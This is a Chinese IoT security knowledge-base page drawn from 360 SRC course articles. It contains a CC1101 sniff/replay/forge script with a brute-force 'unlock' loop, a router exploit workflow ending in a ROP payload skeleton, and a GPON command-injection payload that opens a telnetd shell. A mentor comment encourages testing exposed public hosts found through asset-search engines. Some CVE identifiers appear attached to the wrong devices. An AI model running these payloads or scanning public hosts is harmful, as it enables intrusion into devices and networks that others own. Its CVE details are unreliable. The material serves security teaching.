| **硬件包处理 + 中断 (标准包模式)** | 利用 CC1101 硬件同步字/CRC/长度/地址过滤，仅在「包接收完成/CRC 通过」中断读取 FIFO 完整数据帧 | 最省 CPU、抗干扰强 (硬件滤波)、数据完整性有保障、天然支持地址过滤 | 仅适配标准包格式 (需匹配同步字/CRC/长度/地址)、非标准/自定义协议需回退到波形捕获 | 已知协议 (PT2262/nRF24L01 兼容模式/私有标准帧) 的稳健通信、生产部署 |

#### 从嗅探到重放攻击闭环实战脚本 (Python + `cc1101-python` / `RadioLib` 伪代码)

```python
# 1. 嗅探配置
cc1101.set_freq(433.92e6)
cc1101.set_modulation(Modulation.FSK2)
cc1101.set_sync_word(0xD391)
cc1101.set_packet_format(VariableLength, CRC=True, Whitening=True)
cc1101.set_gdo2(GDO2.SYNC_DETECTED)  # 触发中断

# 2. 捕获合法帧
def on_sync_detected():
    # 等待包接收完成中断 (GDO0/GDO2 配置 PKT_RX_FIFO_THR)
    payload = cc1101.read_rx_fifo()
    if cc1101.check_crc():
        parse_frame(payload)  # 提取地址码、命令码、计数器
        save_to_db(payload)

# 3. 重放攻击
def replay_frame(frame_bytes):
    cc1101.set_gdo0(GDO0.TX_FIFO_THR)
    cc1101.write_tx_fifo(frame_bytes)
    cc1101.strobe(STX)
    wait_tx_done()

# 4. 伪造帧 (修改命令码)
def forge_frame(original, new_cmd):
    frame = bytearray(original)
    frame[CMD_OFFSET] = new_cmd
    frame = recalc_crc(frame)  # 硬件自动 CRC 时无需手工
    return frame

# 5. 暴力遍历固定码地址空间 (20-bit = 1,048,576)
for addr in range(0x00000, 0xFFFFF):
    frame = build_frame(addr=addr, cmd=0x01)  # 开锁命令
    replay_frame(frame)
    time.sleep(0.05)  # 避免触发速率限制/设备死锁
```

---

## 第3讲优秀作业展示：CVE-2018-17068 / CVE-2018-5767 / CVE-2016-5367 复现全流程

> **学员**：厦门理工学院 - 南溟同学  
> **作业要求**：根据网络公开信息，对任意漏洞实践逆向工程、漏洞挖掘、调试及利用整个过程  
> **导师点评**：独立完成环境搭建、认真完成漏洞复现、分析与利用，并尝试对公网受影响主机进行测试  
> **导师建议**：MIPS 反编译目前尚无相对完美的解决方案，建议还是多学习汇编知识，对以后的成长很有帮助

### 漏洞背景对比

| CVE 编号 | 影响组件 | 漏洞类型 | 严重程度 | 典型设备 | 利用条件 |
|----------|----------|----------|----------|----------|----------|
| **CVE-2018-17068** | GPON/EPON 光猫 Web 管理界面 | **命令注入** (ping/traceroute 参数未过滤) | Critical (CVSS 9.8) | 多款光纤路由器/光猫 | 无需认证 / 低权限用户 |
| **CVE-2018-5767** | D-Link DIR-8xx 系列路由器 `hedwig.cgi` | **栈缓冲区溢出** (POST 参数 `username`/`password` 无长度检查 `strcpy`) | Critical (CVSS 9.8) | DIR-816L/825/842/882/895L 等 | 无需认证、LAN/WAN 侧可达 |
| **CVE-2016-5367** | Netgear R7000/R6400 等 `httpd` `UPnP` 处理 | **栈缓冲区溢出** (SOAP `NewInternalClient` 参数 `strcpy`) | Critical (CVSS 9.8) | R7000/R6400/R6300v2/R6250/R6100 等 | 启用 UPnP (默认开启)、LAN 侧 |

### 复现全流程标准化框架 (以 CVE-2018-5767 为例)

#### 固件获取与解包
```bash
# 获取固件
wget http://ftp.dlink.com/.../DIR816L_FW_v1.06.bin
# 识别文件系统
binwalk -Me DIR816L_FW_v1.06.bin
# 提取 squashfs-root
ls _DIR816L_FW_v1.06.bin.extracted/squashfs-root/
```

#### 目标二进制定位与静态分析
```bash
# 定位 hedwig.cgi
find . -name "hedwig.cgi"
file hedwig.cgi  # ELF 32-bit LSB executable, MIPS, MIPS32 rel2 version 1
# IDA Pro / Ghidra 打开
# 关键函数：sub_40xxxx (处理登录 POST)、strcpy 调用点、栈帧布局
# 交叉引用：strings "username" "password" "login" → 定位处理逻辑
```

#### 漏洞根因还原 (伪代码)
```c
// hedwig.cgi 登录处理伪代码
void handle_login(char *post_data) {
    char username[64], password[64];
    // 无长度检查直接提取
    sscanf(post_data, "username=%[^&]&password=%s", username, password);
    // 直接 strcpy 到栈缓冲区
    char buf[128];
    strcpy(buf, username);    // 溢出点 1
    strcpy(buf + 64, password); // 溢出点 2
    // 后续认证逻辑...
}
```
- **栈布局**：`buf[128]` → `$fp` (4B) → `$ra` (4B) → 调用者保存寄存器
- **偏移计算**：`username` 覆盖 `$ra` 需 128 + 4 = 132 字节，`password` 可控更多

#### QEMU 动态调试环境搭建
```bash
# 用户模式 (需根文件系统库)
cp $(which qemu-mips-static) ./squashfs-root/
# 解决动态链接
export LD_LIBRARY_PATH=./squashfs-root/lib:./squashfs-root/usr/lib
# 启动 GDB Server
qemu-mips-static -g 1234 ./squashfs-root/usr/bin/hedwig.cgi
# 另一终端
gdb-multiarch ./squashfs-root/usr/bin/hedwig.cgi
(gdb) target remote localhost:1234
(gdb) set solib-search-path ./squashfs-root/lib
(gdb) b *0x0040xxxx  # 断点在 strcpy 后 / 函数返回前
(gdb) c
```

#### 保护机制检测
```bash
# checksec
checksec --file=./squashfs-root/usr/bin/hedwig.cgi
# 典型输出：NX 启用、ASLR 部分 (PIE 否)、Canary 否、RELRO Partial
# MIPS 32位 ASLR 熵低 (通常 8-10 bit)，可暴力破解或信息泄露绕过
```

#### Exploit 开发 (ROP 链构造)
```python
# pwntools 脚本框架
from pwn import *

context.arch = 'mips'
context.endian = 'big'  # 网络设备通常大端
elf = ELF('./hedwig.cgi')
libc = ELF('./squashfs-root/lib/libc.so.0')  # 或 uclibc

# 1. 偏移确定
offset = 132  # username 覆盖 $ra

# 2. ROP gadgets 搜索 (ROPgadget / ROPper)
# 目标：system("/bin/sh") 或 mprotect(stack, RWX) + shellcode
# 常用 gadget: lw $ra, offset($sp); jr $ra / move $t9, $v0; jalr $t9

# 3. 信息泄露 (如需绕过 ASLR)
# 利用格式化字符串 / 栈读越界 / GOT 泄露 libc_base

# 4. 构造 Payload
payload = b'A' * offset
payload += p32(gadget1_addr)  # 控制 $ra
payload += p32(libc_base + system_offset)
payload += p32(libc_base + binsh_offset)  # 参数 $a0

# 5. 发送利用
# HTTP POST: username=payload&password=xxx
```

#### 远程验证与公网测试 (授权前提下)
```bash
# 本地验证
python3 exploit.py 192.168.1.1
# 获取 Shell 后
# 导师建议：尝试对公网受影响主机进行测试 (需合法授权/规则允许)
# 使用 zoomeye/fofa/360quake 资产测绘定位目标
```

> 交叉参考：[[chimay-red-vulnerability-analysis]]（MIPS/x86双架构固件漏洞实战，含IDA/radare2/gdb/gef/pwndbg工具链完整环境搭建） | [[stack-overflow-fundamentals-tutorial]]（栈溢出原理、EBP/ESP/EIP、ROP链构造入门） | [[rop-linux-x86-beginner-tutorial]]（Linux x86 ROP入门，原理可迁移至MIPS） | [[buuctf-pwn-writeup-collection]]（栈溢出/ROP/ret2libc/堆利用等实战Writeup集合）

### 其他两漏洞关键点速览

#### CVE-2018-17068 (GPON 命令注入)
- **入口**：`/GponForm/diag_Form?images/` 页面 `ping`/`traceroute` 参数
- **载荷**：`127.0.0.1; telnetd -l /bin/sh -p 2323 &` / `$(telnetd -l /bin/sh -p 2323)`
- **绕过**：空格替换 `${IFS}`、编码绕过、命令替换 `{cat,flag}`
- **影响面**：360 Netlab 披露 Moobot/Gafgyt/Fbot 僵尸网络在野利用，[[360-netlab-fiber-router-zero-day-botnet-exploitation]] 有完整攻击链分析

#### CVE-2016-5367 (Netgear UPnP 栈溢出)
- **入口**：`UPnP` `AddPortMapping` SOAP 请求 `NewInternalClient` 参数
- **特殊性**：`httpd` 进程处理 UPnP、栈可执行 (NX 关闭) 或存在 ROP gadget
- **利用**：直接跳转栈 Shellcode (ARM/MIPS) 或 ROP 调用 `system()`
- **参考**：[[xihulunjian-2020-iot-pwn3-ezarmpwn-writeup]] (ARM 栈溢出/UAF/堆利用对比)

---

## 成都站黑客马拉松线下实战环节

> **活动定位**：360 IoT安全人才培养计划的重要线下实战环节，采用「黑客马拉松 + IoT漏洞挖掘」模式，检验线上教学成果、选拔优秀人才、沉淀实战漏洞情报。

### 活动基本信息

| 项目 | 内容 |
|------|------|
| **活动名称** | 360 SRC 黑客马拉松 · 成都站 · IoT漏洞挖掘大奖赛 |
| **主办方** | 360安全应急响应中心 (360 SRC) |
| **举办时间** | 2018年11月30日 18:00 — 12月2日 19:00 (共计 48 小时) |
| **举办地点** | 成都东方广场假日酒店 (锦江区东大街芷泉段231号) |
| **参赛规模** | 9 所高校、10 支战队 (从计划参与高校中选拔) |
| **靶场环境** | 6 款 360 智能硬件产品 (实物设备、真实固件、真实网络环境) |
| **奖励机制** | 5 倍高额漏洞奖金、人气战队奖 (360手机+路由器套装)、锦鲤抽奖 (360产品大礼包) |
| **同步直播** | 48 小时不间断全程直播，公众可实时观摩攻防过程 |
| **特设环节** | **黑客屋附加题** (20 分，难度极高，本届无战队夺取附加分) |

### 赛制规则与流程

1. **签到与环境部署** (11月30日 16:00-18:00)：战队进场、设备分发、网络拓扑搭建、靶机上架
2. **漏洞挖掘主赛程** (11月30日 18:00 — 12月2日 18:00)：
   - 48 小时不间断对 6 款 360 智能硬件进行漏洞挖掘
   - 涵盖固件分析、Web/APP 接口测试、无线协议逆向、硬件调试、侧信道分析等全维度
   - 实时提交漏洞详情 (复现步骤、PoC、影响评估) 至评审系统
   - 专家组实时评分、去重、确认、计分
3. **黑客屋附加题挑战** (赛程中随时可尝试)：
   - 2 道高难度 IoT 安全挑战题 (具体题目见网盘附件)
   - 网盘链接：`https://yunpan.360.cn/surl_yHcrf4DyU58`，提取码：`7171`
   - 首解奖：360安全路由
4. **成果汇报与颁奖** (12月2日 18:00-19:00)：
   - 各战队技术分享 (漏洞挖掘思路、工具链、难点突破)
   - 专家点评、排名公布、奖品发放
   - 人气投票、锦鲤抽奖

### 奖励体系详情

| 奖励类别 | 获奖条件 | 奖品 |
|----------|----------|------|
| **漏洞奖金** | 提交经确认的有效漏洞 | **5 倍** 360 SRC 标准漏洞奖金 (高危漏洞单个可达万元级) |
| **团队排名奖** | 累计漏洞得分前 3 名战队 | 现金奖励 + 证书 + 360 周边礼包 |
| **首解奖 (黑客屋)** | 首位正确完成 **2 道黑客屋附加题** 的用户/战队 | **360安全路由** |
| **人气王奖** | 微信公众号投票/点赞 **人气最高的战队** | **每人获得 360手机 + 360路由器一套** |
| **最红锦鲤** | 转发微博/微信文章，**抽取 1 位粉丝** | **价值 3499 元 360产品大礼包** (手机、行车记录仪、儿童手表、智能摄像机、安仔玩偶、同款帽衫) |

### 黑客屋附加题详情 (补全既有记录)

> 既有页面已记录黑客屋挑战信息，此处补充赛事背景与提交细节。

- **题目数量**：**2 道** (IoT 安全进阶挑战，涉及固件逆向、无线协议分析、硬件调试综合利用)
- **获取方式**：网盘下载 (链接/提取码见上)
- **提交方式** (三种均有效)：
  1. 微信公众号后台发消息
  2. 邮箱：`security@360.cn`
  3. 文章下留言
- **提交格式**：`题号 + 思路 + 答案`
- **活动时间窗口**：2018年12月18日 — 12月30日 (赛后延长接受挑战)
- **本届结果**：**无战队夺取附加分**，体现题目高难度与实战门槛

### 赛事意义与成果沉淀

1. **人才选拔与画像**：通过 48 小时高强度实战，评估学员「漏洞挖掘能力、工具链掌握、团队协作、抗压持久、文档输出」五维画像，为后续深度培养、实习招聘提供依据
2. **实战漏洞情报产出**：挖掘出多枚 360 智能硬件真实漏洞 (含高危 RCE、认证绕过、信息泄露等)，推动产品安全迭代，沉淀漏洞案例库
3. **教学成果验证**：线上课程 (第1-3讲) 知识点在实战中的覆盖率、转化率检验，反哺第4讲及后续课程内容调整 (如加强无线协议逆向、硬件调试比重)
4. **社区生态建设**：48 小时直播 + 社交媒体互动 + 多城市巡回，扩大 IoT 安全人才培养计划影响力，吸引更多高校、学员、安全研究员加入
5. **方法论沉淀**：形成「靶场搭建标准化、漏洞评分标准化、Writeup 输出标准化、工具链开源共享」的黑客马拉松运营 SOP，支撑后续福州站及更多城市复制

> 关联既有记录：[[360-iot-security-talent-training-program]] 中已有「黑客屋附加题挑战信息」章节，本节补充赛事全景、奖励体系、流程细节、人才画像评估维度，构建完整线下实战知识节点。

---

## 知识关联图谱与延伸学习路径

### 核心依赖知识页 (已存在)
| 知识页 | 关联点 | 学习价值 |
|----------|--------|----------|
| [[360-iot-security-talent-training-program]] | 本计划核心课程体系全景 (第3/4/5课) | 宏观把握课程脉络、跨课程知识迁移 |
| [[wireless-signal-reverse-engineering-iot]] | IoT无线电信号逆向工程全流程方法论 | 标准化五步法、SDR硬件选型、协议逆向、攻击验证 |
| [[0w1club-hardware-atlas]] | 社团硬件设备清单 (HackRF/Ubertooth/树莓派/Proxmark3) | 硬件获取路径、租借规则、实战部署细节 |
| [[raspberry-pi-zero-w-badusb]] | 便携平台主控备选 (树莓派 Zero W + P4wnP1/USB Gadget) | HID攻击、物理渗透、双技术路线对比 |
| [[chimay-red-vulnerability-analysis]] | 第3/9课固件漏洞实战 (MIPS/x86双架构、QEMU调试、IDA/radare2/gdb) | 固件逆向→无线协议还原的跨域迁移 |
| [[stack-overflow-fundamentals-tutorial]] / [[rop-linux-x86-beginner-tutorial]] | 栈溢出/ROP基础原理 | 漏洞利用开发核心技能、可迁移至MIPS/ARM |
| [[ble-packet-capture-comparison]] / [[nrf-sniffer-ble-setup-guide]] | BLE/2.4GHz抓包方案对比 (Ubertooth/CC2540/nRF Sniffer) | 便携平台2.4GHz模块选型、蓝牙协议分析 |
| [[automotive-protocol-analysis-uart-ble]] / [[usb-hid-traffic-forensics]] | UART/USB HID/蓝牙协议逆向实战 (1024安全团队车联网赛) | 协议逆向实战案例、波形分析、自动化破解脚本 |
| [[badusb-hid-attack-arduino-leonardo]] | HID攻击原理、Arduino/RPi双平台对比、MITRE ATT&CK映射 | 便携平台HID模块设计、红队物理渗透落地 |
| [[firmwaretotal-iot-firmware-analysis-platform]] | 360固件自动化分析平台、供应链组件复用风险 | 固件获取→漏洞挖掘→无线配置提取的工程化支撑 |
| [[iot-firmware-security-issue-taxonomy]] | IoT固件六大通用安全问题分类学 | 系统性理解固件层面无线相关漏洞成因 |

### 推荐延伸学习路径

#### 路径 A：无线安全研究员 (深度技术)
1. **夯实基础**：完成本页五步法实操 10+ 种协议 (PT2262 → nRF24L01 → ZigBee → 滚动码 → LoRa → WiFi 802.11)
2. **硬件工程化**：自制 **便携审计平台 v2.0** (集成 HackRF/CC1101/nRF52840/RC522/ESP32-S3、PCB 打板、外壳设计、固件开发)
3. **协议逆向进阶**：攻克 **私有滚动码** (KeeLoq 变种、HCS 加密、厂商自定义)、**ZigBee/Thread/Matter 安全模式**、 **LoRaWAN Join 过程**、**WiFi 802.11w/PMF 绕过**
4. **漏洞挖掘**：**射频芯片驱动/协议栈 Fuzzing** (AFL++ QEMU 模式 + 真机插桩)、**侧信道分析** (功耗/电磁/故障注入)、**基带固件逆向** (高通/联发科/展锐基带)
5. **红队落地**：**物理渗透套件** (便携平台 + BadUSB + RFID 克隆 + 社工工具包)、**近场攻击实战** (红队演练、HVV、授权渗透测试)

#### 路径 B：IoT 固件/漏洞研究员 (固件+无线双栖)
1. **固件逆向精通**：[[chimay-red-vulnerability-analysis]] 全流程 → [[iot-security-talent-training-program]] 第7/9课 (CVE-2017-3193/Chimay-Red) → [[d3ctf-2021-d3dev-qemu-escape-writeup]] (QEMU 逃逸)
2. **无线配置提取**：从固件中静态提取 **射频寄存器配置、同步字、加密密钥、频跳序列**、动态调试验证
3. **跨域联动**：固件漏洞 (RCE) → 植入无线攻击模块 (CC1101/HackRF 控制) → 实现 **有线入口 + 无线横向** 组合攻击链
4. **自动化平台**：集成 **FirmwareTotal + SDR 自动化扫描 + 协议解码器 + PoC 生成** 的端到端漏洞挖掘管线

#### 路径 C：安全工程师/红队实战 (工程化落地)
1. **工具链集成**：将本页便携平台、CC1101 脚本、HackRF 命令封装为 **红队工具箱模块** (Cobalt Strike BOF / Aggressor Script / Sliver 扩展 / 自定义 C2 插件)
2. **攻击标准化**：建立 **无线攻击 SOP** (侦察→建模→武器化→投递→利用→持久化→清理)、**证据留存规范**
3. **蓝队对抗**：部署 **RF 入侵检测** (USRP/HackRF 监听异常发射、频谱基线偏差告警)、**蜜罐设备** (模拟脆弱协议诱捕攻击者)、**物理层溯源** (TDOA 定向、发射器指纹识别)

---

## 关键要点回顾

1. **硬件选型遵循「够用即买」**：入门 RTL-SDR，核心 **HackRF One**，专项 Ubertooth/LimeSDR，**自制/集成首选 CC1101**
2. **信号逆向标准化五步法**：频段确认 → IQ捕获 → 调制识别 → 协议逆向 → 攻击验证，形成可复用方法论
3. **CC1101 是低成本 Sub-GHz 研究神器**：SPI 配置寄存器 → 硬件包处理 (同步字/CRC/白化) → GPIO 波形/中断双模式解码
4. **便携审计平台 = MCU + 多射频前端 + WiFi AP + Web前端**，工程化落地是能力跃迁关键
5. **无线安全风险四大核心**：嗅探/重放/伪造/干扰，防御需「加密+认证+新鲜性+抗干扰」四位一体
6. **第3课漏洞复现 (CVE-2018-17068/5767/5367) 标准化流程**：固件解包 → IDA/Ghidra 静态分析 → QEMU+GDB 动态调试 → ROP/命令注入利用开发 → 远程验证
7. **MIPS 逆向难点**：反编译不完美，**汇编阅读能力是核心竞争力** (导师建议)
8. **黑客屋挑战** 体现「以赛促学」，附加题难度高、无人解出，需持续攻关
9. **2018成都站黑客马拉松** 是计划重要线下实战环节：48小时实战、6款实物靶场、10支战队角逐、5倍奖金、全程直播、黑客屋附加题、人气投票、锦鲤抽奖，形成「选拔-培养-沉淀-复制」闭环
10. **跨课程知识迁移**：固件逆向辅助协议还原、硬件调试复用于射频前端带板、利用开发技能迁移至攻击工具链
11. **合规底线**：所有攻击研究、公网测试、工具开发**必须在授权范围内**，遵守《网络安全法》《计算机信息网络国际联网安全保护管理办法》等法规

---

## 交叉引用导航

- **同系列核心页面**：[[360-iot-security-talent-training-program]] | [[0w1club-iot-security-talent-training-program]] | [[iot-security-talent-training-program]]
- **无线信号逆向方法论**：[[wireless-signal-reverse-engineering-iot]]
- **硬件生态与获取**：[[0w1club-hardware-atlas]] | [[raspberry-pi-zero-w-badusb]] | [[badusb-hid-attack-arduino-leonardo]]
- **固件漏洞实战进阶**：[[chimay-red-vulnerability-analysis]] | [[xihulunjian-2020-iot-pwn3-ezarmpwn-writeup]] | [[d3ctf-2021-d3dev-qemu-escape-writeup]]
- **栈溢出/ROP 技能树**：[[stack-overflow-fundamentals-tutorial]] | [[rop-linux-x86-beginner-tutorial]] | [[buuctf-pwn-writeup-collection]]
- **2.4GHz/蓝牙/BLE 分析**：[[ble-packet-capture-comparison]] | [[nrf-sniffer-ble-setup-guide]] | [[automotive-protocol-analysis-uart-ble]] | [[usb-hid-traffic-forensics]] | [[ble-smart-bracelet-protocol-analysis-attack]]
- **IoT 固件安全平台与分类学**：[[firmwaretotal-iot-firmware-analysis-platform]] | [[iot-firmware-security-issue-taxonomy]] | [[dr-iot-iot-security-assessment-methodology]]
- **360 IoT 实战案例库**：[[360-netlab-fiber-router-zero-day-botnet-exploitation]] | [[draytek-vigor-zero-day-command-injection-analysis]] | [[iot-firmware-backdoor-detection-analysis]]

---

> 本页面基于 360安全应急响应中心微信公众号归档文章《IoT安全课堂第4讲:无线电信号逆向与伪造》及《预告·互动丨成都成不成，手下见真章！》结构化沉淀，整合第3讲优秀作业展示、黑客屋挑战信息、2018成都站黑客马拉松线下实战全景、硬件选型实战经验、CC1101 自制全流程、便携审计平台工程化设计，旨在构建可检索、可关联、可复用的 IoT 无线安全人才培养知识库核心节点。

## 来源

- [360安全应急响应中心-201408-202303_158](../sources/360安全应急响应中心-201408-202303_158.md)
- [360安全应急响应中心-201408-202303_161](../sources/360安全应急响应中心-201408-202303_161.md)
